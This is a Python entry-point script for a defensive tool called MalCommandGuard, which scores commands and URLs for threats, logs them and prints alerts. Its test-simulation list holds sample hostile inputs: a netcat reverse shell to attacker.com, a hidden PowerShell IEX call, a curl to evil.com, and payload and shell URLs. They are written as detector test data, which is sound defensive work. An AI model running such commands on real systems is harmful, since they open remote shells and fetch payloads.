#!/usr/bin/env python3

import sys
import os
import signal
import time
import platform
from threading import Thread, Event
from pathlib import Path

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try:
    from monitor import SystemMonitor
    from detector import ThreatDetector
    from logger_simple import SecurityLogger
    from config import Config
except ImportError as e:
    print(f"[ERROR] Failed to import required modules: {e}")
    print("[ERROR] Make sure all files are in the same directory:")
    print("  - main.py")
    print("  - monitor.py")
    print("  - detector.py")
    print("  - logger.py")
    print("  - config.py")
    sys.exit(1)


class MalCommandGuard:

    def __init__(self):
        print("[INFO] Initializing MalCommandGuard components...")

        try:
            print("  → Loading configuration...")
            self.config = Config()
            print(f"  ✓ Config loaded. Log dir: {self.config.LOG_DIR}")

            print("  → Initializing security logger...")
            self.logger = SecurityLogger(self.config.LOG_FILE)
            print(f"  ✓ Logger initialized")

            print("  → Loading threat detector...")
            self.detector = ThreatDetector()
            print(f"  ✓ Threat detector loaded")

            print("  → Setting up system monitor...")
            self.monitor = SystemMonitor(self.on_event_detected)
            print(f"  ✓ System monitor ready")

            self.running = Event()
            self.running.set()
            self._setup_signal_handlers()

            print(f"[✓] MalCommandGuard initialized successfully")
            print(f"[INFO] Platform: {platform.system()}")
            print(f"[INFO] Log file: {self.config.LOG_FILE}")

        except Exception as e:
            print(f"[ERROR] Failed to initialize MalCommandGuard: {e}")
            import traceback
            traceback.print_exc()
            sys.exit(1)

    def _setup_signal_handlers(self):
        try:
            signal.signal(signal.SIGINT, self.signal_handler)

            if platform.system() != 'Windows':
                signal.signal(signal.SIGTERM, self.signal_handler)
        except Exception as e:
            print(f"[WARNING] Could not setup all signal handlers: {e}")

    def signal_handler(self, signum, frame):
        print(f"\n[INFO] Received signal {signum}. Shutting down MalCommandGuard...")
        self.shutdown()

    def on_event_detected(self, event_type, data):
        try:
            if not isinstance(data, str) or not data.strip():
                return

            threat_level, reason, category = self.detector.analyze(event_type, data)


            event_record = {
                'timestamp': time.time(),
                'type': event_type,
                'data': data,
                'threat_level': threat_level,
                'reason': reason,
                'category': category
            }

            self.logger.log_event(event_record)

            self.display_alert(event_record)

        except Exception as e:
            error_msg = f"Error processing {event_type} event: {e}"
            print(f"[ERROR] {error_msg}")
            try:
                self.logger.log_error(error_msg)
            except:
                pass

    def display_alert(self, event_record):
        try:
            threat_level = event_record.get('threat_level', 'UNKNOWN')
            event_type = event_record.get('type', 'unknown')
            data = event_record.get('data', '')
            reason = event_record.get('reason', 'No reason provided')

            use_colors = platform.system() != 'Windows' or os.getenv('FORCE_COLOR') == '1'

            if use_colors:
                colors = {
                    'MALICIOUS': '\033[91m',
                    'SUSPICIOUS': '\033[93m',
                    'LEGITIMATE': '\033[92m',
                    'RESET': '\033[0m'
                }
            else:
                colors = {
                    'MALICIOUS': '',
                    'SUSPICIOUS': '',
                    'LEGITIMATE': '',
                    'RESET': ''
                }

            color = colors.get(threat_level, colors['RESET'])

            if threat_level in ['MALICIOUS', 'SUSPICIOUS']:
                print(f"\n{color}[ALERT - {threat_level}]{colors['RESET']}")
                print(f"Type: {event_type.upper()}")
                print(f"Data: {data[:100]}{'...' if len(data) > 100 else ''}")
                print(f"Reason: {reason}")
                print(f"Time: {time.strftime('%Y-%m-%d %H:%M:%S')}")
                print("-" * 50)
            elif self.config.VERBOSE_MODE:
                truncated_data = data[:50] + ('...' if len(data) > 50 else '')
                print(f"{color}[INFO - {threat_level}]{colors['RESET']} {event_type}: {truncated_data}")

        except Exception as e:
            print(f"[ERROR] Failed to display alert: {e}")

    def run_test_simulation(self):
        print("\n" + "=" * 60)
        print("Running Test Simulation")
        print("=" * 60)

        test_data = [
            ("command", "ls -la /home/user"),
            ("command", "powershell -nop -w hidden -c IEX"),
            ("command", "nc -e /bin/sh attacker.com 4444"),
            ("url", "https://www.google.com"),
            ("url", "http://malware-samples.com/payload.exe"),
            ("url", "https://bit.ly/suspicious_link"),
            ("command", "echo 'SGVsbG8gd29ybGQ=' | base64 -d && curl http://evil.com"),
            ("command", "python script.py"),
            ("url", "http://192.168.1.100:8080/shell.jsp"),
            ("command", "sudo whoami && id && ps aux")
        ]

        for i, (event_type, data) in enumerate(test_data, 1):
            print(f"\n[TEST {i}/{len(test_data)}] Testing {event_type}: {data[:60]}{'...' if len(data) > 60 else ''}")
            self.on_event_detected(event_type, data)
            time.sleep(0.5)

        print(f"\nTest simulation complete! Check log file: {self.config.LOG_FILE}")

    def start_monitoring(self):
        print("\n" + "=" * 60)
        print("🛡MalCommandGuard - Security Monitoring System")
        print("=" * 60)
        print(f"Log file: {self.config.LOG_FILE}")
        print(f"Verbose mode: {'ON' if self.config.VERBOSE_MODE else 'OFF'}")
        print(f"Platform: {platform.system()}")

        if platform.system() == 'Windows':
            print("⚠️  Windows detected - some monitoring features may be limited")

        print("Starting monitoring...")
        print("Press Ctrl+C to stop")
        print("=" * 60)

        try:

            monitor_thread = Thread(target=self.monitor.start_monitoring, args=(self.running,), daemon=True)
            monitor_thread.start()

            while self.running.is_set():
                try:
                    time.sleep(1)
                except KeyboardInterrupt:
                    break

        except KeyboardInterrupt:
            print("\n[INFO] Monitoring interrupted by user")
        except Exception as e:
            print(f"[ERROR] Monitoring error: {e}")
            try:
                self.logger.log_error(f"Monitoring error: {e}")
            except:
                pass
        finally:
            self.shutdown()

    def shutdown(self):
        if not self.running.is_set():
            return

        print("\n[INFO] Shutting down monitoring system...")
        try:
            self.running.clear()

            if hasattr(self, 'monitor'):
                self.monitor.stop_monitoring()

            if hasattr(self, 'logger'):
                self.logger.close()

            print("[INFO] MalCommandGuard stopped successfully.")

        except Exception as e:
            print(f"[ERROR] Error during shutdown: {e}")

        try:
            sys.exit(0)
        except SystemExit:
            os._exit(0)


def print_usage():
    print("MalCommandGuard - Security Monitoring System")
    print("\nUsage:")
    print("  python main.py [options]")
    print("\nOptions:")
    print("  --test, -t     Run test simulation only")
    print("  --monitor, -m  Start full monitoring (default)")
    print("  --help, -h     Show this help message")
    print("\nExamples:")
    print("  python main.py --test     ")
    print("  python main.py --monitor  ")
    print("  python main.py            ")


def main():
    print("Starting MalCommandGuard...")
    print(f"Python version: {sys.version}")
    print(f"Platform: {platform.system()}")

    args = sys.argv[1:] if len(sys.argv) > 1 else ['--test']

    if '--help' in args or '-h' in args:
        print_usage()
        return

    if sys.version_info < (3, 6):
        print("[ERROR] Python 3.6 or higher is required")
        sys.exit(1)

    print("[INFO] Checking dependencies...")

    try:
        import psutil
        import re
        import json
        import threading
        print("[✓] All dependencies found")
    except ImportError as e:
        print(f"[ERROR] Missing required dependency: {e}")
        print("[INFO] Install with: pip install psutil")
        sys.exit(1)

    print("[INFO] Initializing MalCommandGuard...")

    try:
        guard = MalCommandGuard()
        print("[✓] MalCommandGuard initialized successfully")

        if '--test' in args or '-t' in args or len(args) == 0:

            print("[INFO] Running in test mode...")
            guard.run_test_simulation()

            print("\n" + "=" * 50)
            try:
                response = input("Continue with live monitoring? (y/N): ").strip().lower()
                if response in ['y', 'yes']:
                    guard.start_monitoring()
                else:
                    print("[INFO] Monitoring cancelled by user")
                    guard.shutdown()
            except KeyboardInterrupt:
                print("\n[INFO] Cancelled by user")
                guard.shutdown()
        else:
            guard.start_monitoring()

    except Exception as e:
        print(f"[CRITICAL] Failed to start MalCommandGuard: {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)


if __name__ == "__main__":
    main()